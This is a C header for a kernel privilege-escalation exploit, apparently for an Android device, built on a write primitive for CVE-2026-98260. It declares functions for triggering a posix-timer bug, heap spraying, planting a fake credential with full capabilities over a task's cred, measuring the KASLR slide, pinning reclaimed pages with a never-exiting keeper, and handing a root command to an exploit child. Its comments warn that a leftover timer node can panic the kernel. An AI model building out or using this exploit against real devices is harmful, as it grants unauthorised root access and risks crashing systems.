#ifndef LSPRIVILEGE_POSIX_TIMER_CORE_H
#define LSPRIVILEGE_POSIX_TIMER_CORE_H

/*
 * CVE-2026-98260 write primitive, ported from the standalone chain
 * (Nothing3_6.6.127_Jailbreak research/cve-2026-98260/zjns_nothing/timer.c).
 *
 * This unit owns the trigger, the order-1 spray and the fake-credential
 * payload. It is a ported upstream primitive: the statement order and the
 * constant geometry are preserved; only the device facts and the child
 * protocol are parameters. The route policy wraps it, and the backend owns
 * the W1/W2/W3 sequence.
 *
 * A plant leaves a stale timerqueue node; reaping it can panic the kernel.
 * Every process that used this unit must end without reaping that node, or
 * reboot. `ptimer_setup` may run once per process.
 */

#include <stdint.h>
#include <sys/types.h>

#ifdef __cplusplus
extern "C" {
#endif

struct ptimer_config {
    uint64_t timer_site_low21;    /* low 21 bits of the do_timer_create site */
    uint64_t timer_site_static;   /* full link-time address of that site */
    uint32_t timer_alloc_size;    /* posix_timer slab bytes */
    uint32_t cred_req_size;       /* cred_jar request bytes */
    uint32_t cred_alloc_size;     /* cred_jar bytes_alloc */
    uint32_t task_alloc_size;     /* task_struct bytes_alloc */
    uint64_t copy_process_low21;  /* low bits of the copy_process site */
    uint64_t slide;               /* KASLR slide (runtime - image address) */
    uint64_t image_base;          /* KIMAGE_TEXT_BASE */
    uint64_t root_user_off;       /* image-relative symbol offsets */
    uint64_t init_user_ns_off;
    uint64_t init_ucounts_off;
    uint64_t init_groups_off;
    uint64_t fullcap;             /* capability word copied into the fake cred */
    int32_t cpu;                  /* trigger CPU (profile recommended_main_cpu) */
};

/* Pin, enable trace events, discover per-boot ids, calibrate the linear-map
 * base, prefill timers and open the spray pool. Returns 0 on success. */
int ptimer_setup(const struct ptimer_config *config);

/* One write. `fake` selects the fake-credential payload (target must be
 * task->cred); otherwise the write stores zero. Target is a direct-map
 * address. Returns 0 after the write landed. */
int ptimer_write(const struct ptimer_config *config, uint64_t target, int fake);

/* KASLR slide measured by setup (runtime site - profile static site). */
uint64_t ptimer_slide(void);

/* Fake-credential node address from the last successful fake write (0 when
 * the last write was not a successful fake plant). */
uint64_t ptimer_last_plant(void);

/* Fork a keeper that inherits the spray sockets/trace fds and never exits,
 * so the reclaimed pages cannot be freed by the exploit process exiting.
 * Returns 0 after the keeper was started. */
int ptimer_retain_pages(void);

/* True after the one process-wide setup completed. */
int ptimer_ready(void);

/* Fork+exec the exploit child, trace its exec cred allocation and the parent's
 * copy_process task allocation. On success receives the child pid, its task
 * address, the exec cred address and the parent-side cmd/uid pipe ends. */
int ptimer_spawn_child(const struct ptimer_config *config,
                       const char *handoff_command, pid_t *pid, uint64_t *task,
                       uint64_t *cred, int *cmd_write, int *uid_read);

/* Child side: called from main() after exec when the environment marker is
 * present. Waits for 'C' (uid report), 'F' (seccomp probe), 'G'/'X' (exec the
 * backend-prepared handoff command). Never returns. */
void ptimer_child_main(const char *handoff_command, int cpu);

#ifdef __cplusplus
}
#endif

#endif
